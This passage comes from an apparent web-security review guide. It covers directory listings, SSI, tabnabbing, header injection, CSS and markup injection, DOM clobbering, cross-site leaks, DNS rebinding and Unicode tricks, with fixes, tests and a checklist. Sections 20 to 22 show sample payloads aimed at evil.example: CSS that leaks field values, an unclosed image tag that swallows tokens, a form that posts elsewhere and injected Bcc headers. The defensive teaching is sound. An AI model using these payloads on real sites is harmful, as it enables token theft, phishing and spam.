- Listing off: nginx `autoindex off;` (the default), Apache `Options -Indexes`, Tomcat `listings` = `false`, no `serve-index` or `UseDirectoryBrowser()` on user data, no `browse` in Caddy's `file_server`. Go: serve through a wrapper that answers 404 for folders without an index page.
- Deny what slips through, as a second layer: dotfiles and backup endings. Keep `/.well-known/` reachable.
  ```nginx
  location ^~ /.well-known/ { try_files $uri =404; }
  location ~ /\. { return 404; }
  location ~* \.(bak|old|orig|save|swp|sql|dump|map|log)$ { return 404; }
  ```
- Source maps: upload them to the error tracker and delete them from the published folder. A published map is not a hole by itself (the JavaScript is public anyway); it becomes a finding when it shows secrets, internal addresses or comments that help an attacker.
- `robots.txt` hides nothing: it is a public list. Put only harmless paths in it, protect the rest with a login, and use `X-Robots-Tag: noindex` for public pages that should not be found. Strip HTML comments in the build.
- `TRACE` off (`TraceEnable off` in Apache, no `allowTrace="true"` in Tomcat).

**Test.** Start the production image locally and request a folder without an index page, a dotfile, one backup name and one `.map` file: each answers 404 (or 403), `/.well-known/security.txt` still works if you have it. A build test that lists the published folder and fails on any ending outside an allowlist keeps it that way. Playbook: fix-playbooks-platform.md §26.

## 18. Server-side includes and edge includes (SSI, ESI; CWE-97)

**Exploit.** Some web servers scan the finished page for commands such as `<!--#include virtual="/x" -->` or `<!--#exec cmd="..." -->`. If user text reaches such a page unescaped, or a user can upload a `.shtml` file, the **server** carries out the command: it reads files or runs programs. Caches and CDNs have a similar language (`<esi:include src="..."/>`): injected tags make the edge fetch an internal address or paste another page into the answer.

**Indicators.** The SSI line in "Grep first": nginx `ssi on`, Apache `Options +Includes`, `AddOutputFilter INCLUDES`, `XBitHack on`, `.shtml` files, ESI switched on in Varnish (`do_esi`) or at the CDN. Without one of these there is no finding. With one, trace which pages contain user text.

**Fix.** Switch the feature off; templates do this job. If it must stay: only for a folder that users cannot write to, Apache `Options +IncludesNOEXEC` instead of `+Includes`, user text HTML-escaped before it enters the page (an escaped `&lt;!--#` is harmless), `.shtml` refused at upload (§10), ESI processed only for answers where the application asked for it with a header, and only towards fixed hosts. **Test:** save the text `<!--#echo var="DATE_LOCAL" -->` in a field and open the page: the text is shown as typed, no date appears. Playbooks: fix-playbooks-code.md §7 (text treated as a template) and §8.

## 19. Links that open a new tab: reverse tabnabbing (CWE-1022)

**Exploit.** A page you link to in a new tab can get a handle on your tab (`window.opener`) and send it to another address. The user returns to what looks like your site, sees a login form, and types the password into a copy.

**What is still true.** Current browsers treat `target="_blank"` on links as `noopener` by default, so a plain link is low severity (older browsers and embedded web views). These are still open today: `window.open(url)` without `noopener`, a **named** target (`target="help"`), and `rel="opener"`.

**Indicators.** The `_blank` and `window.open` lines in "Grep first". It matters when the address comes from users or leads to another site. Check the helper that turns addresses in text into links.

**Fix.** `rel="noopener noreferrer"` on every link that leaves the site, set once in the link component or sanitizer; `window.open(url, "_blank", "noopener")` (the call then returns `null`, so code that needs the handle for your own pop-up keeps it only for your own origin); `Cross-Origin-Opener-Policy: same-origin` (or `same-origin-allow-popups` when a sign-in or payment pop-up needs the handle) as a second layer. **Test:** render a user link and assert the `rel` value; in the browser, open it and check that `window.opener` is `null` in the new tab. Playbook: fix-playbooks-code.md §79.

## 20. Line breaks in headers, mail and event streams (CWE-93, CWE-113, CWE-88)

Headers, mail and Server-Sent Events are text formats where a line break starts the next field. User text with a line break (`\r\n`, in a URL `%0d%0a`) therefore adds fields of its own.

**Exploits.**
- **HTTP answers (response splitting).** A file name, redirect target, language or tracking value is copied into a header: `Content-Disposition: attachment; filename="<user text>"`. The line break adds `Set-Cookie` (session fixation) or ends the headers and starts a page of the attacker's (XSS, poisoned cache). Current Node, Go, Java servers, PHP `header()` and Python `http.client` refuse or strip line breaks in most places; hand-written servers, old runtimes, proxies and header strings joined by hand do not.
- **Mail headers.** A contact form puts the visitor's address or subject into the mail. `a@b.example\r\nBcc: list...` turns the form into a spam sender under your name; with a second empty line the attacker also writes the body. Extra recipients in one field (`a@x.example,b@y.example`) need no line break at all.
- **SMTP and IMAP commands.** Code that talks to a mail server directly, or a webmail that passes a folder name to IMAP, lets a line break add a whole command.
- **sendmail arguments.** The sender address passed as an extra parameter (`mail(..., "-f" . $from)`) becomes program options (lang-php.md sink table).
- **Event streams (SSE).** `data: ${text}\n\n` with a line break in `text` ends the event and starts another one with the attacker's `event:` name.

**Indicators.** The header and mail lines in "Grep first". For each: is the value from a user (file name, name, subject, address), and is a library building the message or is text joined?

**Fix.** Let a library build the message and give it **separate values**, never a finished header string (Python `email.message.EmailMessage`, Nodemailer fields, Jakarta Mail `setSubject`, Symfony Mailer, Rails Action Mailer). Refuse values that contain `\r`, `\n` or `\0`; do not just remove them. The sender is a fixed address of yours and the visitor's address goes into `Reply-To`, checked as exactly one address. File names: `filename*=UTF-8''` plus the percent-encoded name, or the framework's download helper. SSE: send JSON (`JSON.stringify` escapes line breaks) or write one `data:` line per line of text.
```python
from email.message import EmailMessage
def contact_mail(visitor: str, subject: str, text: str) -> EmailMessage:
    if any(c in v for v in (visitor, subject) for c in "\r\n\0") or "," in visitor or ";" in visitor:
        raise ValueError("bad address or subject")
    m = EmailMessage()                       # also refuses line breaks itself
    m["From"], m["To"], m["Reply-To"], m["Subject"] = "web@example.com", "support@example.com", visitor, subject
    m.set_content(text)
    return m
```
**Test.** Subject, address and file name with `\r\nBcc: x@example.com` or `\r\nX-Test: 1` → 400, or one mail with one recipient and no new header. Against a running copy use a mail catcher on your own machine, never a real mail server. Playbook: fix-playbooks-code.md §76.

## 21. Markup and style injection when scripts are blocked (CWE-79, CWE-80, CWE-74, CWE-610)

A strict CSP stops injected scripts, not injected HTML or CSS. Testers then try this:
- **HTML only.** A `<form action="https://evil.example">` around your own fields, a fake login box, `<meta http-equiv="refresh">`, `<base href>`, or an unclosed `<img src="https://evil.example/?` that swallows the following text (tokens included) into its address.
- **CSS injection.** User text inside a `<style>` block, a `style` attribute or a "custom theme" field: cover the page with a fake message, hide a warning, or read attribute values one character at a time with rules like `input[value^="a"] { background: url(https://evil.example/a) }`. That can leak a CSRF token.
- **Resource manipulation.** The address of a script, frame, style sheet, image or `fetch` is taken from the URL (`iframe.src = params.get("page")`): the page loads the attacker's content, or runs it when it is a script.

**Indicators.** The style line in "Grep first"; `.src`, `.href`, `.action` and `import(` set from the URL or stored text (sinks in §1).

**Fix.** Escape HTML as in §1. Sanitizers: forbid `style`, `form`, `input`, `base`, `meta` and `link` for user content (`DOMPurify.sanitize(x, { FORBID_TAGS: ["style", "form"], FORBID_ATTR: ["style"] })`). Themes: accept a checked colour (`^#[0-9a-fA-F]{6}$`) or a name from a list, never free CSS. Resource addresses: a name looked up in your own list. CSP additions that help here: `form-action 'self'`, `base-uri 'none'`, `style-src` and `img-src` limited to known hosts. Their limits: `form-action 'self'` still allows a form that posts to your **own** addresses, and nothing in CSP stops `<meta http-equiv="refresh">` or a `<label for>` that moves a click to one of your buttons. So also strip `button`, `label`, `textarea`, `select` and the attributes `for`, `form` and `formaction`. **Test:** a `<form>` and a `style` attribute in stored text are gone after rendering; a theme colour `red;} input{...` → 400; `?page=//evil.example` loads nothing foreign. Playbook: fix-playbooks-code.md §8.

## 22. Client-side template injection and DOM clobbering (CWE-1336, CWE-79)

**Client-side template injection.** The server prints user text into a page that Angular, AngularJS, Vue or Alpine then reads as a **template**: `{{ ... }}` in a display name is executed in the browser, although the server escaped `<` and `>` correctly. Typical cause: a server-rendered page with `ng-app` or `createApp(...).mount("#app")` around content that contains user text, or a `template:` string built from data. AngularJS has had no security fixes since January 2022: its presence is a finding of its own. **Fix:** mount the framework only on parts without server-rendered user text; hand data over as JSON or props; `v-pre` (Vue) or `ng-non-bindable` (Angular) around user text; never compile templates from data. **Test:** the text `{{7*7}}` is shown as typed, not as `49`.

**DOM clobbering.** Allowed, harmless-looking HTML overwrites JavaScript variables: the browser makes elements with an `id` or `name` available as properties of `window` and `document`. `<a id="config" href="https://evil.example/x.js">` turns `window.config || {}` into the attacker's value, and the script loads from there. **Fix:** do not read settings from undeclared globals (`const` inside a module; check the type before use); sanitizer option `SANITIZE_NAMED_PROPS: true` (DOMPurify) or strip `id` and `name` from user HTML. **Test:** sanitize `<a id="config"></a><form name="body"></form>` and assert that no plain `id="config"` or `name="body"` remains. Playbooks: fix-playbooks-code.md §7, §8.

## 23. Data other sites can observe: script inclusion and cross-site leaks (CWE-200, CWE-203, CWE-942)

**Cross-site script inclusion (XSSI).** A `<script src="https://your-site/...">` on any other site loads your answer **with the visitor's cookies** where cookies are sent cross-site. If that answer is JavaScript with personal data (JSONP, a generated `user.js`, a service returning `callback({...})`), the other site reads it.

**Cross-site leaks (XS-Leaks).** The other site cannot read your page but can observe side effects: did the image load or fail, how many frames does the window contain, how long did it take, did a download start? From "`/search?q=...` gives results or not" it learns private facts about the logged-in visitor.

**Indicators.** The JSONP line in "Grep first"; scripts generated per user; search, "is this mine" and file addresses that answer differently (200 or 404, redirect or not, number of frames) depending on the user's data and that can be opened with GET.

**Fix.** No personal data in JavaScript files; remove JSONP and use CORS with an exact list (§4). JSON with `Content-Type: application/json` and `nosniff`. Session cookie `SameSite=Lax` or `Strict`. Then one shared rule on the server for everything behind the login: refuse requests with `Sec-Fetch-Site: cross-site` unless they are a normal page navigation (`Sec-Fetch-Mode: navigate`, GET, not into a frame). `Cross-Origin-Resource-Policy: same-origin`, `Cross-Origin-Opener-Policy: same-origin`, `frame-ancestors` (§5, §6). Sensitive search uses POST. **Test:** a personal JSON or script address requested with `Sec-Fetch-Site: cross-site` and `Sec-Fetch-Mode: no-cors` → 403; `?callback=x` changes nothing. Playbook: fix-playbooks-code.md §79.

## 24. Client-side path traversal (CWE-22, CWE-352)

**Exploit.** The front end puts a value from the page address into the path of its own API call: `` fetch(`/api/items/${id}`) ``. A link with `id` = `../users/me/delete?x=` makes the victim's own app call another address, with the victim's login **and** the anti-CSRF token. Testers call it "CSRF without a cross-site request". With GET it can load attacker-controlled JSON, for example an uploaded file, and lead to XSS.

**Indicators.** The `fetch` line in "Grep first", restricted to values that come from the URL, from router parameters (they arrive decoded: `%2F` becomes `/`) or from stored data.

**Fix.** Check the format first (`/^[0-9]+$/`, a UUID), then `encodeURIComponent(id)`, in **one** API client that takes a path pattern and values separately. `encodeURIComponent` alone leaves `..` as it is, so reject `.` and `..`. Server: no state change on GET, 404 for unexpected paths. **Test:** call the client with `../users/me`, `..`, `%2e%2e%2fusers` → no request is sent. Playbook: fix-playbooks-code.md §79.

## 25. Service workers and offline copies (CWE-524, CWE-829)

**What can go wrong.** A service worker is a script that sits between your pages and the network and keeps running after the tab is closed. 1) Its address or the scripts it loads (`importScripts(...)`) come from a parameter or from a folder with uploads: one XSS or upload becomes permanent control over all pages below it. 2) It stores **personal** API answers in Cache Storage: the next user of the device sees them after logout. 3) A faulty version keeps serving old, vulnerable pages after you shipped the fix.

**Indicators.** The service-worker line in "Grep first". Read the `fetch` handler: what does it store, and is anything behind a login among it? `Service-Worker-Allowed: /` widens its reach.

**Fix.** A fixed, same-origin worker address outside every upload folder; no parameters in it; `importScripts` only with your own files. Store only public build files; never store answers with `Cache-Control: no-store` or from `/api/`. On logout delete the caches (`caches.keys()` then `caches.delete`) and send `Clear-Site-Data: "cache", "storage"`. Serve the worker file with `Cache-Control: no-cache` and keep a tested "unregister" version ready. CSP `worker-src 'self'`. **Test:** log in, open a personal page, log out, go offline, open the address again: no personal data.

## 26. Local and internal services reachable through the browser: DNS rebinding (CWE-350, CWE-346)

**Exploit.** A service listens on `localhost` or in the office network and has no login, "because only we can reach it": a developer tool, a desktop helper, a router page, a local AI or MCP server. The victim opens the attacker's page. The attacker's domain first points to their own server and seconds later to `127.0.0.1`. For the browser it is still the same site, so the page can read the local service. (For requests that **your server** makes, see access-control-and-apis.md §8.)

**Indicators.** The listen and host-check lines in "Grep first": a service bound to `127.0.0.1` or `0.0.0.0` without a check of `Host`; dev servers with the host check switched off (`allowedHosts: true`, `disableHostCheck: true`).

**Fix.** Compare `Host` with a fixed list (`localhost:PORT`, `127.0.0.1:PORT`) and refuse everything else with 403; check `Origin` for requests that carry one; require a token or login even on localhost; use HTTPS for internal services (the certificate does not fit the attacker's name). Keep the dev server's host check on. **Test:** `curl -H "Host: evil.example" http://127.0.0.1:PORT/` → 403. Playbook: fix-playbooks-code.md §35.

## 27. Unicode and upper/lower case (CWE-176, CWE-178, CWE-180)

**Exploit.** Different characters become the same one after a conversion. 1) Filter first, convert later: full-width `＜script＞` or `．．／` passes the check, and NFKC turns it into `<script>` or `../`. 2) Account mix-up: a reset for `ADMIN@EXAMPLE.COM` written with a special letter (`ı` without a dot becomes `I` in upper case; `K`, the Kelvin sign, becomes `k` in lower case) matches the victim's row, and the mail goes to the address **as typed**. 3) Two user names that look or compare the same in the database (its collation ignores case or accents) but not in the code. 4) One character becomes many (`ﷺ` becomes 18), so a length check before the conversion is wrong.

**Indicators.** The normalisation and case lines in "Grep first". Compare the order: convert → check → use is right, check → convert → use is the bug. Does the database compare with the same rules as the code?

**Fix.** At the entry: check that the text is valid Unicode, convert **once** (NFC for text, NFKC plus case folding for login names), then check, then use and store exactly that value. A unique index on the converted form. Send reset and verification mail only to the address **stored in the database**. Limit login names to a plain character set where the product allows it. **Test:** full-width `../`, a Kelvin sign in a user name and an upper-case address with a dotless `ı` → rejected, or no mail to an address that is not stored. Playbook: fix-playbooks-code.md §58 (two parts read the same input differently), §20 for reset mails.

## 28. Feature flags that switch security (CWE-602, CWE-636, CWE-489)

**Exploit.** 1) The browser receives the flags (`{"mfaRequired": false, "adminPanel": false}`), the user changes them there, and the server never checks again. 2) A header, cookie or parameter (`?ff_new_checkout=1`) overrides a flag in production. 3) The flag service is down and the default is "check off". 4) An old code path behind a flag nobody removed has not received the last fixes. 5) The flag list sent to every browser names unreleased features and customers.

**Indicators.** The flag line in "Grep first". For each flag that guards a login step, a permission, a limit or a payment: where is it evaluated, who may override it, which default applies on an error?

**Fix.** Flags decide what is **shown**; permission checks on the server decide what is **allowed** and run with the flag on or off. Evaluate security flags on the server only, default to the stricter value on an error or timeout, no override from requests in production, changes logged and limited to few people, every flag with an owner and an end date. Send the browser only the flags the current page needs. **Test:** for both flag states and for "flag service unreachable": the protected address without permission → 403. Playbooks: fix-playbooks-code.md §14, §17.

## 29. WebAssembly (CWE-602, CWE-119, CWE-284, CWE-400)

A `.wasm` file in the browser is public code, like JavaScript: anyone can read, change and call it. Check these points; leave out what does not exist in the repo.
- **Secrets and decisions inside the module.** Keys, internal addresses, licence, price or permission checks: move them to the server (`strings module.wasm` shows constants; debug names and source maps are stripped for release).
- **Memory errors.** C, C++ and unsafe Rust keep their bugs inside WebAssembly: an overflow cannot leave the module's memory, but it can change other values there, which then reach the page. Fix in the source (lang-rust-c-cpp.md, fix-playbooks-code.md §38). Treat everything that comes out of the module as untrusted before it enters HTML (§1), `eval`-like glue such as `EM_ASM`, or objects (§14a).
- **Rights of modules on the server** (Wasmtime, Wasmer, WasmEdge, wazero, edge functions, plug-ins): each module gets only the imports it needs; no `/` as a mounted folder, read-only where possible, no full environment, no open network (SSRF, access-control-and-apis.md §8). A fresh instance per tenant or request.
- **Limits.** Maximum memory, a time or fuel limit per call, a size limit for modules that users upload, and compilation in a separate process.
- **Page settings.** CSP `'wasm-unsafe-eval'` instead of `'unsafe-eval'`. `Cross-Origin-Embedder-Policy` only when threads need it.

**Test.** Unit tests for exported functions with empty, maximum-length and over-long input under a sanitizer build; a server-side module that loops or asks for too much memory is stopped by the limit; reading a file outside its folder fails.

---

## Checklist

- [ ] Every escape-hatch sink (`innerHTML`, `dangerouslySetInnerHTML`, `v-html`, `|safe`, `bypassSecurityTrust*`, `html_safe`, `Html.Raw`, `text/template`, `render_template_string`) traced; user data sanitized or encoded for the context
- [ ] URL attributes and redirects restricted to http(s) or relative paths; open-redirect checks reject `//` and `/\`
- [ ] Strict nonce/hash CSP as a header (per-response nonce, `object-src 'none'`, `base-uri 'none'`, `frame-ancestors`), reporting configured; Trusted Types where feasible
- [ ] CSRF: Fetch Metadata + exact Origin fallback, or synchronizer / signed double-submit; no state-changing GETs; every `csrf.disable` or exempt justified
- [ ] CORS: exact-match allowlist, `Vary: Origin`, no reflected origin with credentials, no `null`, no suffix or regex bugs
- [ ] Header set per the table; `X-Powered-By` removed; `no-store` on sensitive responses
- [ ] postMessage listeners check `e.origin` exactly; no `'*'` target with sensitive data; no tokens or PII in web storage
- [ ] Third-party scripts have SRI or are self-hosted; payment-page script inventory (PCI 6.4.3) and tamper detection (11.6.1) flagged for manual verification
- [ ] DOMPurify config not widened (`ADD_TAGS`/`ADD_ATTR`/URI regex), no mutation after sanitizing, library current
- [ ] Uploads: allowlist + magic bytes, random names, outside the webroot, size caps, sandbox domain, `attachment` + `nosniff`; SVG converted or sanitized and never served inline from the app origin
- [ ] Archive extraction is zip-slip safe (resolved path inside dest, links rejected, size/count caps)
- [ ] Email templates auto-escape; HTML-to-PDF renderers run without JS/`file://`/internal network access
- [ ] No deep merge of request data; `__proto__`/`constructor`/`prototype` keys blocked; scalar params type-checked (no array/object smuggling); outbound query strings built with an encoder
- [ ] CSV/XLSX exports neutralize cells starting with `=`, `+`, `-`, `@`, tab, CR
- [ ] File paths and URLs decoded first, then checked, and the checked value is the one used; paths canonicalized and prefix-checked, or replaced by ID mapping
- [ ] Proxy chain uses HTTP/2 end-to-end or rejects ambiguous CL/TE; dynamic responses `no-store, private`; unkeyed headers not reflected
- [ ] Cookie-authenticated JSON APIs refuse non-JSON content types and method overrides; back ends fail closed when a gateway header is missing; authenticated API responses are `no-store`/`private` and never keyed without the user
- [ ] Host header allowlisted; absolute URLs built from config
- [ ] Money and limit flows atomic (conditional UPDATE, unique constraints, row locks), idempotency keys on payment and order APIs, server-side prices and state machine
- [ ] Crypto: AEAD with unique nonces, CSPRNG for tokens, constant-time compares, TLS verification on, TLS 1.2+
- [ ] Security decisions fail closed; no empty catch around auth; transactions roll back; generic errors with a correlation ID; debug off
- [ ] Security events logged; no secrets or PII in logs; CR/LF neutralized or structured logging
- [ ] Published folder holds build output only: no listing, backups, dumps, dotfiles, sample pages or telling comments; source maps not published; `TRACE` off
- [ ] SSI and ESI off, or out of reach of user text and uploads
- [ ] New-tab links and `window.open` use `noopener`; no header, mail field or event-stream line is joined from user text
- [ ] User HTML cannot bring `style`, `form`, `base`, or plain `id`/`name`; no browser template is built from data; no JSONP or personal data in scripts
- [ ] Values in API paths checked and encoded in the front end; service worker stores no personal answers; local services check `Host`
- [ ] Unicode converted once, before the check; mails go to the stored address; security flags checked on the server and strict on failure; WebAssembly modules hold no secrets and run with limits
- [ ] Proxy files read (§11a): no `$uri` or loose capture in `proxy_pass`, `return` or headers; `Upgrade` only for `websocket` on its route; no open proxy or `CONNECT`; `alias` slashes match; no body on GET/HEAD/OPTIONS
- [ ] Framework caches keyed on every input; decoders limited to needed formats, with size limits and patched native libraries; PDF options are constants
- [ ] Tag, attribute and component names from a fixed list; Trusted Types policies really clean; one-click sensitive pages resist DoubleClickjacking
- [ ] An error in a state check never means "not installed" or "not locked"; related values read together; rounding rule fixed; signatures not used as IDs
